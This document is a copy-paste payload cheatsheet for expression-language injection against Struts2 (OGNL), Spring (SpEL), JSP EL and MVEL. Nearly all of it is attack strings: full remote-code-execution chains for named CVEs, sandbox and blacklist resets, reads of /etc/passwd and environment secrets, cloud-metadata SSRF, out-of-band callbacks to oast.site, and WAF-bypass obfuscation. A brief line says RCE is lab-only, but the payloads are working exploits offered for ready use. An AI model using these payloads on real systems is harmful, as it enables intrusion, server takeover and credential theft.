# Copy-paste payload library & cheatsheet

Grab-and-go payloads. Replace `‹…›` placeholders, swap OS commands for benign probes
(`id`/`whoami`/`sleep`), and **mark RCE lab-only**. Always lead with the `7*7`/`111*111`
eval proof before firing an RCE chain. Legend: `‹…›` placeholder · `⚑` gotcha · `★`
high-signal.

---

## 0. Detection probes (fire these first)

```
${7*7}     %{7*7}     #{7*7}     ${{7*7}}     *{7*7}         → 49 = server-side eval
${7*'7'}                                                      → 49 Java EL (not 7777777 = Jinja/Twig)
#{T(java.lang.Math).random()}                                → SpEL confirmed (T() operator)
%{#context}                                                   → OGNL confirmed
${pageContext}  ${applicationScope}                           → JSP-EL confirmed
1+1  (via script:: / rule field)                              → MVEL (org.mvel2.CompileException on error)
/‹app›/${(111*111)}/index.action                              → S2-057 eval proof (→12321)
```

---

## 1. OGNL / Struts2

### Member-access resets (pick by version — see `02`/`06`)
```
# legacy flag flip
#_memberAccess["allowStaticMethodAccess"]=true

# object swap (2.3.20+/2.5.2)
(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)

# clear OgnlUtil blacklists (2.3.24.1+/2.5.x)
(#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())
```

### OGNL RCE tail (OS-aware, streams output back)
```
%{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess=#dm).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}
```

### OGNL file read / OOB / sleep
```
%{@org.apache.commons.io.IOUtils@toString(new java.io.FileInputStream('/etc/passwd'))}
new java.net.URL('http://‹ID›.oast.site/'+@java.lang.System@getProperty('user.name')).openStream()
@java.lang.Thread@sleep(10000)
```

### Per-CVE delivery
```
# CVE-2017-5638 S2-045 — Content-Type REQUEST HEADER:
Content-Type: %{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}

# CVE-2017-5638 S2-046 — multipart filename:
Content-Disposition: form-data; name="x"; filename="%{‹chain-above›}\u0000b"

# CVE-2013-2251 S2-016 — query string:
?redirect:${(#a=@java.lang.Runtime@getRuntime().exec('id').getInputStream()),(#b=@org.apache.commons.io.IOUtils@toString(#a)),(#out=@org.apache.struts2.ServletActionContext@getResponse().getWriter()),(#out.println(#b)),(#out.close())}

# CVE-2018-11776 S2-057 — URL path:
/‹app›/${(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#ct=#attr['struts.valueStack'].context).(#cr=#ct['com.opensymphony.xwork2.ActionContext.container']).(#ou=#cr.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ou.setExcludedClasses('')).(#ou.setExcludedPackageNames('')).(#q=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())).(#q)}/x.action

# CVE-2020-17530 S2-061 / CVE-2021-31805 S2-062 — double-eval %{} attribute (BeanMap bypass):
%{(#instancemanager=#application["org.apache.tomcat.InstanceManager"]).(#stack=#attr["com.opensymphony.xwork2.util.ValueStack.ValueStack"]).(#bean=#instancemanager.newInstance("org.apache.commons.collections.BeanMap")).(#bean.setBean(#stack)).(#context=#bean.get("context")).(#bean.setBean(#context)).(#macc=#bean.get("memberAccess")).(#bean.setBean(#macc)).(#emptyset=#instancemanager.newInstance("java.util.HashSet")).(#bean.put("excludedClasses",#emptyset)).(#bean.put("excludedPackageNames",#emptyset)).(#arglist=#instancemanager.newInstance("java.util.ArrayList")).(#arglist.add("id")).(#execute=#instancemanager.newInstance("freemarker.template.utility.Execute")).(#execute.exec({#arglist.toString().substring(1,#arglist.toString().length()-1)}))}

# CVE-2023-50164 S2-066 / CVE-2024-53677 S2-067 — upload param pollution (NOT OGNL, lab-only):
#  multipart: part name "Upload" (file bytes = benign .jsp), plus a duplicate CASE-VARIANT
#  part "uploadFileName" (or "top.UploadFileName") = "../../‹webapp›/marker.jsp"
#  then GET /marker.jsp  → confirm write (use a benign marker, not a shell, off-lab)
```

---

## 2. SpEL (Spring)

### RCE
```
T(java.lang.Runtime).getRuntime().exec('id')
new java.lang.ProcessBuilder(new String[]{'bash','-c','id'}).start()
new String(T(java.lang.Runtime).getRuntime().exec(new String[]{'bash','-c','id'}).getInputStream().readAllBytes())
#{T(java.lang.Runtime).getRuntime().exec('whoami')}
# reflection (type-filter bypass):
#{''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(T(java.lang.Runtime).getRuntime(),'id')}
```

### File / SSRF / secret / sleep
```
new java.util.Scanner(new java.io.File('/etc/passwd')).useDelimiter('\\A').next()
new java.net.URL('http://169.254.169.254/latest/meta-data/').openStream()
T(java.net.InetAddress).getByName('‹ID›.oast.site')
T(java.lang.System).getenv()
#{@environment.getProperty('spring.datasource.password')}
T(java.lang.Thread).sleep(10000)
```

### Per-CVE delivery
```
# CVE-2022-22963 Spring Cloud Function — header:
POST /functionRouter
spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwn")

# CVE-2022-22947 Spring Cloud Gateway — actuator route:
POST /actuator/gateway/routes/x  {"id":"x","filters":[{"name":"AddResponseHeader","args":{"name":"R","value":"#{new String(T(java.lang.Runtime).getRuntime().exec(new String[]{'id'}).getInputStream().readAllBytes())}"}}],"uri":"http://ex.com"}
POST /actuator/gateway/refresh  ;  GET /x  ;  DELETE /actuator/gateway/routes/x

# CVE-2024-38807 Spring Data MongoDB @Query / Aggregation SpEL — inject via method arg that reaches ?#{...}:
‹arg›=__#{T(java.lang.Runtime).getRuntime().exec('id')}__

# CVE-2026-59273 Spring Security ELRequestMatcher — request field evaluated as SpEL:
‹matched field›: T(java.lang.Runtime).getRuntime().exec('id')
```

---

## 3. JSP / Jakarta EL

```
# info leak (no method call):
${pageContext.request.remoteAddr}   ${header['host']}   ${applicationScope}   ${sessionScope}   ${cookie.JSESSIONID.value}   ${pageContext.servletContext.serverInfo}
# reflective RCE (EL 3.0):
${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
${request.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')}
# double-evaluation (submit, wait for 2nd EL pass):
${7*7}        then        ${''.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}
# JSF deferred:
#{facesContext.externalContext.request}
```

---

## 4. MVEL

```
# detect:
1+1        script::1+1
# RCE (usually unsandboxed):
Runtime r = Runtime.getRuntime(); r.exec("id");
new java.lang.ProcessBuilder({'bash','-c','id'}).start()
T(java.lang.Runtime).getRuntime().exec('id')
# Apache Unomi CVE-2020-13942 (value after script:: is MVEL):
script::Runtime r = Runtime.getRuntime(); r.exec('touch /tmp/POC');
# easy-rules-mvel CVE-2023-50571 (condition/action):
condition = "T(java.lang.Runtime).getRuntime().exec('id')"
```

---

## 5. WAF-bypass snippets (layer onto a working chain)

```
# keyword split
T(java.lang.' + 'Runtime)            @java.lang.Run'+'time@getRuntime()
# char-code string
new String(new byte[]{105,100})      T(java.lang.Character).toString(105)+T(java.lang.Character).toString(100)
# reflection (no literal Runtime token)
''.getClass().forName('java.'+'lang.Runtime')
# OGNL unicode escapes
#_memberAccess    @java.lang.Runtime@getRuntime()
# double URL-encode braces (path/namespace)
%2524%257B(111*111)%257D
# alternate exec gadget
freemarker.template.utility.Execute    javax.script.ScriptEngineManager    groovy.lang.GroovyShell
```

---

## 6. One-line triage reminders

- `7*7` before `Runtime`. Confirm eval, confirm engine, confirm sandbox, *then* RCE.
- OGNL RCE almost always needs a **member-access reset** first (`02`/`06`).
- SpEL RCE needs a **`StandardEvaluationContext`**; `SimpleEvaluationContext` may cap you at
  read/DoS (`04`/`06`).
- JSP-EL is often **info-leak only** unless EL ≥3.0 / double-eval.
- MVEL is usually **unsandboxed** → shortest path to RCE when present.
- Struts upload CVEs (S2-066/067) are **not OGNL** — different bug, different PoC (`02`).
